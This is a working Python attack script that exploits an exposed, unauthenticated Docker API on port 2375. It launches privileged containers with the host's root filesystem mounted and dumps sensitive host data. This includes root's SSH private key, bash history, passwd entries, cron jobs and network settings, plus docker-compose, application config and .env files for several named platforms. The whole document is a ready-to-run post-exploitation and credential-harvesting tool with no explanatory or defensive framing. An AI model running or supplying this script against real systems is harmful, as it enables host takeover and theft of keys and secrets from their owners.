#!/usr/bin/env python3
"""Docker 2375 - extract more host data"""
import os
import json, urllib.request, time, base64

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
NGINX_IMG = "nginx:alpine"

def api(method, path, data=None):
    req = urllib.request.Request(f"{BASE}{path}", method=method)
    if data is not None:
        req.data = json.dumps(data).encode()
        req.add_header("Content-Type", "application/json")
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.read()

def mount_exec(cmd_list):
    """Create temp container with host mount, run command, cleanup"""
    config = {
        "Image": NGINX_IMG,
        "Cmd": cmd_list,
        "HostConfig": {"Binds": ["/:/host:ro"], "Privileged": True}
    }
    try:
        new_c = json.loads(api("POST", "/containers/create", config))
        new_id = new_c.get("Id","")
        if not new_id: return f"FAIL: {new_c}"
        api("POST", f"/containers/{new_id}/start")
        time.sleep(2)
        api("POST", f"/containers/{new_id}/wait")
        logs = api("GET", f"/containers/{new_id}/logs?stdout=1&stderr=1")
        api("DELETE", f"/containers/{new_id}?force=true")
        text = logs.decode("utf-8","replace")
        out = []
        for line in text.split("\n"):
            if len(line) > 8:
                out.append(line[8:])
            else:
                out.append(line)
        return "\n".join(out)
    except Exception as e:
        return f"ERROR: {e}"

# 1. Get SSH keys
print("=== /root/.ssh (if exists) ===")
print(mount_exec(["/bin/sh", "-c", "ls -la /host/root/.ssh/ 2>&1; echo '---'; cat /host/root/.ssh/id_rsa 2>/dev/null; cat /host/root/.ssh/authorized_keys 2>/dev/null"]))

# 2. Get host network config
print("\n=== /etc/hosts ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/etc/hosts 2>/dev/null"]))

# 3. Get Docker Compose / app configs
print("\n=== /root directory listing ===")
print(mount_exec(["/bin/sh", "-c", "ls -la /host/root/ 2>&1"]))

# 4. Check each app directory for config files
print("\n=== App configs ===")
for app in ["aurora-platform", "beidou-platform", "heating-cloud", "shield-platform", "star-platform"]:
    config = mount_exec(["/bin/sh", "-c", f"ls /host/root/{app}/ 2>&1; echo '---'; cat /host/root/{app}/docker-compose* 2>/dev/null; cat /host/root/{app}/application*.yml 2>/dev/null; cat /host/root/{app}/application*.properties 2>/dev/null; cat /host/root/{app}/.env 2>/dev/null"])
    if config and len(config) > 10:
        print(f"\n[{app}]:")
        print(config[:1500])

# 5. Get /etc/ssh/sshd_config and auth logs
print("\n=== SSH config ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/etc/ssh/sshd_config 2>/dev/null | grep -i 'permit\|password\|key\|auth' | head -20"]))

# 6. Check cron jobs
print("\n=== Cron jobs ===")
print(mount_exec(["/bin/sh", "-c", "ls -la /host/etc/cron* 2>&1; cat /host/etc/crontab 2>/dev/null; cat /host/etc/cron.d/* 2>/dev/null"]))

# 7. Get bash history
print("\n=== Root bash history ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/root/.bash_history 2>/dev/null | tail -100"]))

# 8. Check /etc/passwd for all users
print("\n=== /etc/passwd ===")
passwd = mount_exec(["/bin/sh", "-c", "cat /host/etc/passwd 2>/dev/null | grep -E '/home|/root' | grep -v nologin"])
print(passwd)

# 9. Get all user home dirs
print("\n=== Home directories ===")
print(mount_exec(["/bin/sh", "-c", "ls -la /host/home/ 2>&1"]))

# 10. Get network interfaces and routing
print("\n=== Network ===")
print(mount_exec(["/bin/sh", "-c", "ip addr 2>/dev/null || ifconfig 2>/dev/null; echo '---'; ip route 2>/dev/null || route -n 2>/dev/null"]))
